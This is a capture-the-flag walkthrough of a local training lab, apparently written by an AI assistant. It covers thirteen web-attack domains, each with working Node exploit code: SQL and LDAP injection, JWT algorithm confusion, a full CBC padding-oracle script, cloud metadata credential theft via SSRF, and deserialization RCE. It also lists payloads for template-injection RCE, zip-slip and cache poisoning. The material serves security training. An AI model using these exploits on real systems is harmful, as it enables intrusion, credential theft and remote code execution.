# NULL//VOID — 13-Domain Walkthrough (overview)

One representative flag captured **end-to-end** per domain, then a one-line summary of the rest.
Flag values are intentionally omitted — this shows *technique + exploit steps*, not answers.

> **Base URL used below:** `http://127.0.0.1:8080` (host lab, HARD mode).

---

## The universal 5-phase chain (applies to all 98 nightmare flags)

Every capture is the same loop. Learn it once:

```
1. RECON    GET /vault?id=N          → body.brief is base64 → decode it → it names the bug
2. EXPLOIT  attack the hardened endpoint → recover a 24-hex "shard" (shardN:xxxxxxxx...)
3. POW      find X such that sha256(shard + ":" + X) starts with "0000"  (~tens of k hashes)
4. REDEEM   POST /vault {id, shard, proof:X}  → returns sealed_b64
5. DECODE   key = sha256(shard);  flag = sealed_bytes XOR key  → NEON{...}
```

Minimal redeem+decode helper (Node), reused for every domain below:

```js
const crypto = require('crypto'), T='http://127.0.0.1:8080';
const sha = s => crypto.createHash('sha256').update(String(s)).digest('hex');
function pow(shard){ for(let i=0;;i++) if(sha(`${shard}:${i}`).startsWith('0000')) return String(i); }
async function redeem(id, shard){
  const proof = pow(shard);
  const {sealed_b64} = await (await fetch(`${T}/vault`,{method:'POST',
    headers:{'content-type':'application/json'}, body:JSON.stringify({id,shard,proof})})).json();
  const key = crypto.createHash('sha256').update(shard).digest();
  const b = Buffer.from(sealed_b64,'base64'), o = Buffer.alloc(b.length);
  for(let i=0;i<b.length;i++) o[i]=b[i]^key[i%key.length];
  return o.toString('utf8');            // -> NEON{...}
}
```

So each domain below only shows **phase 2 (the exploit that yields the shard)**; then you always call `redeem(id, shard)`.

---

## A · Recon & Information Disclosure — *representative: #11 forced browsing*

**Recon:** brief hints at an undocumented debug API behind a guessable token.
**Exploit:**
```js
const shard = (await (await fetch(`${T}/api/v2/debug`,
  { headers:{ 'x-debug-token':'nightmare' } })).json()).shard11;
```
You discover `/api/v2/debug` by fuzzing paths, then notice it leaks a hint about the `x-debug-token` header; the token is a weak guess.

**Rest of domain:** #1 `robots.txt` disallow entries point to secret paths · #10 `.env` served as a static file · #91 `/.git/config` exposed → read repo internals · #92 `/static/app.js.map` leaks original source with an embedded API key.
**Lesson:** attack surface is bigger than the UI — enumerate paths, headers, and leftover dev artifacts first.

---

## B · SQL & NoSQL Injection — *representative: #38 UNION-based SQLi*

**Recon:** a directory lookup echoes DB rows; input is concatenated into the query.
**Exploit:**
```js
const u = "' UNION SELECT k,v FROM nm_vault WHERE k='shard38'-- ";
const j = await (await fetch(`${T}/api/directory?u=`+encodeURIComponent(u))).json();
const shard = JSON.stringify(j).match(/[0-9a-f]{24}/)[0];
```
You match the result column count, then `UNION SELECT` straight out of the secret table.

**Rest of domain:** #3 `' OR 1=1--` auth bypass · #12 **blind** boolean SQLi (extract char-by-char via `substr(...)='x'`, ~384 requests) · #37 **second-order** (payload stored first, fires on a later query) · #39 **error-based** (`extractvalue()` leaks data in the error string) · #40 **time-based blind** (`SLEEP`-style, read bit-by-bit from response latency) · #41 **NoSQL** (`{"$ne":"x"}` operator injection).
**Lesson:** injection has many shapes — in-band, blind, error, time, and non-SQL stores.

---

## C · Other Injection — *representative: #42 LDAP injection (the 1-request flag)*

**Recon:** a login proxies to an LDAP directory; the filter is built from raw input.
**Exploit (one shot, ~40 ms):**
```js
const shard = (await (await fetch(`${T}/api/ldap?user=*&pass=*`)).json()).shard42;
```
`*` is the LDAP wildcard — `(&(user=*)(pass=*))` matches the first entry and authenticates you.

**Rest of domain:** #13 **OS command injection** (`127.0.0.1 & echo ...` → RCE) · #21 **SSTI** (EJS `<%= process.mainModule.require('child_process')... %>` → RCE) · #22 **XXE** (external entity reads a local file) · #43 **XPath** (`x' or '1'='1`) · #44 **CRLF** (`%0d%0a` injects a response header) · #45 **SSI** (`<!--#exec cmd="id"-->`) · #46 **CSV formula injection** (`=1+1` runs in a spreadsheet export).
**Lesson:** any time user input crosses into an interpreter (shell, template, XML, LDAP, XPath, CSV), that interpreter's syntax is an attack surface.

---

## D · XSS & Client-Side — *representative: #67 DOM-based XSS*

**Recon:** a client-side scanner endpoint reflects how a fragment would be handled by the DOM sink.
**Exploit:**
```js
const frag = '<img src=x onerror=alert(1)>';
const shard = (await (await fetch(`${T}/api/dom/scan?frag=`+encodeURIComponent(frag))).json()).shard67;
```
The payload reaches a sink (e.g. `innerHTML`/`location.hash`) without sanitisation → script executes.

**Rest of domain:** #4 reflected · #5 stored · #17 WAF/filter bypass (SVG vector) · #68 **mXSS** (sanitised string *mutates* back into live HTML) · #69 **CSP bypass** via JSONP gadget · #70 **postMessage** origin not checked · #71 **cross-site WebSocket hijack** · #72 **DOM clobbering** (`<a id=defaultUrl>` overrides a JS var) · #73 **reverse tabnabbing** (`target=_blank` + `window.opener`) · #74 **dangling markup** (unclosed tag exfiltrates following HTML) · #75 **client prototype pollution** (`__proto__.srcdoc`) · #76 client-side open redirect (`javascript:` sink).
**Lesson:** XSS isn't just `<script>` — sinks, sanitiser mutations, framing, messaging, and prototype gadgets all lead to client-side takeover.

---

## E · Auth / Session / JWT / OAuth / SAML — *representative: #49 RS256→HS256 algorithm confusion*

**Recon:** the API verifies RS256 JWTs but the verify routine trusts the token's `alg` header.
**Exploit:** fetch the server's **public** RSA key, then sign an HS256 token using that public key *as the HMAC secret*:
```js
const pub = await (await fetch(`${T}/keys/rsa`)).text();
const b64u = o => Buffer.from(JSON.stringify(o)).toString('base64url');
const h=b64u({alg:'HS256',typ:'JWT'}), p=b64u({role:'admin'});
const sig = crypto.createHmac('sha256', pub).update(`${h}.${p}`).digest('base64url');
const tok = `${h}.${p}.${sig}`;
const shard = (await (await fetch(`${T}/api/jwt2/verify`,{method:'POST',
  headers:{'content-type':'application/json'}, body:JSON.stringify({token:tok})})).json()).shard49;
```
The verifier sees `alg:HS256`, grabs the public key it already has, and checks the HMAC with it — which the attacker can compute because the public key is… public.

**Rest of domain:** #2 default creds · #8 forge JWT · #9 user-enum + spray · #16 **crack** a weak JWT secret · #36 **`alg:none`** (empty signature accepted) · #47 **`kid` path traversal** (point key id at a known file) · #48 **`jku`/`jwks` SSRF** (serve your own key set) · #50 OAuth `redirect_uri` token theft · #51 OAuth missing `state` (CSRF) · #52 **SAML signature stripping** · #53 session fixation · #54 reset host-poisoning · #55 2FA bypass · #56 predictable remember-me token.
**Lesson:** token systems fail at the *verification* step — trust the algorithm, the key source, or the signature blindly and it's game over.

---

## F · Access Control / Authorization — *representative: #57 BOLA (object-level)*

**Recon:** an API returns a document by numeric id with a per-user token, but never checks the token *owns* that id.
**Exploit:**
```js
const shard = (await (await fetch(`${T}/api/v3/docs/1?token=guesttoken`)).json()).shard57;
```
A low-priv token reads document `1`, which belongs to someone else.

**Rest of domain:** #6 **IDOR** (base64-wrapped ref, still guessable) · #7 path traversal · #15 **mass assignment** (`{"attributes":{"role":"admin"}}` at signup) · #58 **broken function-level auth** (`X-Role: admin` header trusted) · #59 **HTTP parameter pollution** (`?role=user&role=admin` — validator reads the first, logic uses the last).
**Lesson:** authentication ≠ authorization — the server must check *this user may touch this object/function*, every time.

---

## G · Business Logic & API Abuse — *representative: #66 replay / nonce reuse*

**Recon:** a payment confirm endpoint takes a `nonce`+`sig` but never invalidates a used nonce.
**Exploit:** get one valid ticket, then confirm it **twice**:
```js
const t = await (await fetch(`${T}/api/pay/ticket`)).json();
await fetch(`${T}/api/pay/confirm?nonce=${t.nonce}&sig=${t.sig}`);          // 1st
const shard = (await (await fetch(`${T}/api/pay/confirm?nonce=${t.nonce}&sig=${t.sig}`)).json()).shard66; // replay
```

**Rest of domain:** #28 **race condition** (fire 30 parallel redeems → double-spend) · #29 negative-quantity cart · #30 GraphQL introspection leak · #60 excessive data exposure · #61 **method override** (`X-HTTP-Method-Override: DELETE`) · #62 GraphQL alias batching (5× `login()` in one query dodges rate limit) · #63 rate-limit bypass via rotating `X-Forwarded-For` · #64 **workflow skip** (hit `/checkout/complete` without paying) · #65 integer-overflow pricing.
**Lesson:** the app can be perfectly "secure" at every endpoint and still be broken by *how the steps combine* — timing, order, repetition, and economic logic.

---

## H · Cryptography — *representative: #78 CBC padding oracle* (the heavyweight — 6,247 requests)

**Recon:** an endpoint decrypts your ciphertext and reveals (via status/field) whether the **padding** was valid.
**Exploit (concept):** for each block, forge the previous block byte-by-byte; a "padding ok" response leaks one intermediate byte at a time → recover full plaintext without the key:
```js
const chunk=(b,n)=>{const o=[];for(let i=0;i<b.length;i+=n)o.push(b.subarray(i,i+n));return o;};
const tgt = await (await fetch(`${T}/api/po/target`)).json();
const iv=Buffer.from(tgt.iv,'hex'), ct=Buffer.from(tgt.ct,'hex');
const oracle = async (ivb,block)=>(await (await fetch(`${T}/api/po?data=`+
  Buffer.concat([ivb,block]).toString('hex'))).json()).padding==='ok';
const blocks=[iv,...chunk(ct,16)], plain=Buffer.alloc(ct.length);
for(let b=1;b<blocks.length;b++){                       // for each ciphertext block
  const prev=blocks[b-1], cur=blocks[b], inter=Buffer.alloc(16), found=Buffer.alloc(16);
  for(let pad=1;pad<=16;pad++){                          // recover from last byte inward
    const pos=16-pad, forged=Buffer.alloc(16);
    for(let k=pos+1;k<16;k++) forged[k]=inter[k]^pad;
    for(let g=0;g<256;g++){ forged[pos]=g; if(await oracle(forged,cur)){ inter[pos]=g^pad; break; } }
    found[pos]=inter[pos]^prev[pos];
  }
  found.copy(plain,(b-1)*16);
}
// strip PKCS7 padding, submit recovered plaintext to get the shard
```
**Measured:** 3 blocks, **6,247 oracle queries, ~52 s**, 100% deterministic.

**Rest of domain:** #77 **ECB** byte-at-a-time decrypt · #79 **CBC bit-flipping** (flip a ciphertext bit → flip `admin=0`→`1`) · #80 **hash length-extension** · #81 **predictable PRNG** (LCG — predict next token) · #82 **timing side-channel** (leak secret via response-time per char) · #83 unsalted-MD5 crack · #84 **keystream reuse** (two-time pad XOR) · #85 signature stripping (empty HMAC accepted) · #86 **textbook RSA** blinding (forge a signature using RSA's multiplicative property).
**Lesson:** crypto breaks at *usage*, not the cipher — modes, padding, nonces, randomness, and signature checks. These you must **implement**, not guess.

---

## I · SSRF / Cloud / Container / Infra — *representative: #96 cloud IMDSv2 token theft*

**Recon:** a fetch endpoint can reach the instance metadata service; IMDSv2 needs a session token first (PUT), then the creds (GET).
**Exploit (two-step):**
```js
const t = (await (await fetch(`${T}/api/cloud/imds?method=PUT&path=/latest/api/token`,
  {method:'POST'})).json()).token;
const shard = (await (await fetch(`${T}/api/cloud/imds?method=GET`+
  `&path=/latest/meta-data/iam/security-credentials/role&token=${t}`)).json()).SecretAccessKey;
```

**Rest of domain:** #14 SSRF to internal service · #32 SSRF→IMDS creds · #87 **DNS rebinding** (`&resolve=127.0.0.1`) · #88 SSRF via **open-redirect** chain · #89 SSRF via **gopher://** (talk raw to Redis) · #90 **Spring Actuator** `/actuator/env` leaks a secret · #93 **zip-slip** (`../../etc/cron.d/evil` on extract) · #95 **Docker socket** (`/containers/json` → host control) · #25 container **privilege escalation** (drop a `.sh` into a sudo-sourced hooks dir → root).
**Lesson:** "the server makes requests for you" is a doorway to internal services, cloud creds, and the host itself.

---

## J · File & Path — *representative: #94 path-normalization bypass*

**Recon:** a file endpoint strips `../` — but only **once**, non-recursively.
**Exploit:**
```js
const name = '....//....//secret.txt';   // strip the inner "../" once → leaves "../../"
const shard = (await (await fetch(`${T}/api/file?name=`+encodeURIComponent(name))).json()).shard94;
```
`....//` → after one removal of `../` → `../` survives. Classic broken-sanitiser bypass.

**Rest of domain:** #7 path traversal (`....//nm_shard7.txt`) · #26 **LFI** (include a local file as a page) · #18 **malicious upload** (polyglot `evil.svg.jpg` served back as SVG → stored XSS/RCE vector).
**Lesson:** a sanitiser that runs once, or checks extension not content, is a sanitiser you can defeat.

---

## K · HTTP Protocol / Caching / DoS — *representative: #97 host-header injection*

**Recon:** the app trusts `X-Forwarded-Host` to build absolute URLs / routing decisions.
**Exploit:**
```js
const shard = (await (await fetch(`${T}/api/host-echo`,
  { headers:{ 'x-forwarded-host':'evil.attacker.com' } })).json()).shard97;
```

**Rest of domain:** #19 CSRF · #20 open redirect · #23 **CORS** (`Origin: *.evil.com` reflected with credentials) · #31 clickjacking (no `X-Frame-Options`) · #33 **HTTP request smuggling** (CL.TE desync — two requests share one socket) · #34 **web cache poisoning** (`X-Forwarded-Host` cached and served to others) · #98 **web cache deception** (append `.css` → private page cached publicly) · #99 **ReDoS** (catastrophic backtracking input).
**Lesson:** between the client and the app sit proxies, caches, and parsers — disagreements between them are their own vulnerability class.

---

## L · Insecure Deserialization — *representative: #35 Node deserialization → RCE*

**Recon:** a session-restore endpoint deserialises attacker JSON with a library that revives functions.
**Exploit:**
```js
const blob = JSON.stringify({ rce: '_$$ND_FUNC$$_function(){ return process.env.NM35 }()' });
const t = await (await fetch(`${T}/session/restore`,{method:'POST',
  headers:{'content-type':'application/x-www-form-urlencoded'}, body:'data='+encodeURIComponent(blob)})).text();
const shard = t.match(/[0-9a-f]{24}/)[0];
```
The `_$$ND_FUNC$$_` marker makes the deserialiser execute the function → code runs server-side.

**Rest of domain:** #24 **prototype-pollution** deserialization (`constructor.prototype.nmpoll` → pollutes every object, flips an admin check).
**Lesson:** never deserialise untrusted input with a format that can carry code or mutate the object model.

---

## M · Simulated Cross-Domain (binary / mobile / AD) — *representative: #100 steganography (LSB)*

**Recon:** an endpoint returns a base64 image; a message is hidden in the **least-significant bit** of each byte.
**Exploit:** extract LSBs, regroup into bytes, read the ASCII message, submit it:
```js
const j = await (await fetch(`${T}/api/stego`)).json();
const buf = Buffer.from(j.data,'base64');
let bits=''; for(const b of buf) bits += (b & 1);
let msg=''; for(let i=0;i+8<=bits.length;i+=8) msg += String.fromCharCode(parseInt(bits.slice(i,i+8),2));
const shard = (await (await fetch(`${T}/api/stego/submit?msg=`+encodeURIComponent(msg))).json()).shard100;
```
A guess won't work — you must actually run the LSB extraction.

**Rest of domain:** #101 **reverse-engineer a keygen** (recover the seed→key transform and generate a valid key) · #102 **Kerberoasting** (AES-128-ECB TGS ticket, crack the service password offline with a wordlist, decrypt it) · #103 **buffer overflow** (construct a 16-byte filler + overwrite the saved return address with the target value) · #104 **mobile hardcoded secret** (grep the app "strings" for an embedded `API_SECRET`).
**Lesson:** these can't be hosted "for real" by a web app, so each is gated on *performing the actual technique* — stego extraction, keygen math, offline ticket crack, overflow layout, binary strings — not on a lucky input.

---

## Big picture across all 13

| Domain | Flags | Core skill it drills |
|---|---|---|
| A Recon | 5 | enumerate the real attack surface |
| B SQL/NoSQL | 7 | injection in every form (in-band, blind, time, error, NoSQL) |
| C Other injection | 8 | input crossing into any interpreter |
| D XSS/client | 13 | sinks, sanitiser mutation, framing, messaging, gadgets |
| E Auth/JWT/OAuth/SAML | 16 | breaking the *verification* step |
| F Access control | 6 | authz ≠ authn, per-object checks |
| G Business logic/API | 9 | how steps combine (order, timing, repetition, economics) |
| H Crypto | 10 | *implement* real attacks on mode/padding/nonce/signature |
| I SSRF/cloud/container | 10 | server-as-proxy → internal, cloud creds, host |
| J File/path | 3 | defeating broken sanitisers |
| K HTTP/caching/DoS | 8 | proxy/cache/parser disagreements |
| L Deserialization | 2 | code-carrying / object-mutating input |
| M Simulated | 5 | adjacent disciplines done for real |

Pick any domain and I'll expand it into a full per-flag deep walkthrough (every payload, every step).
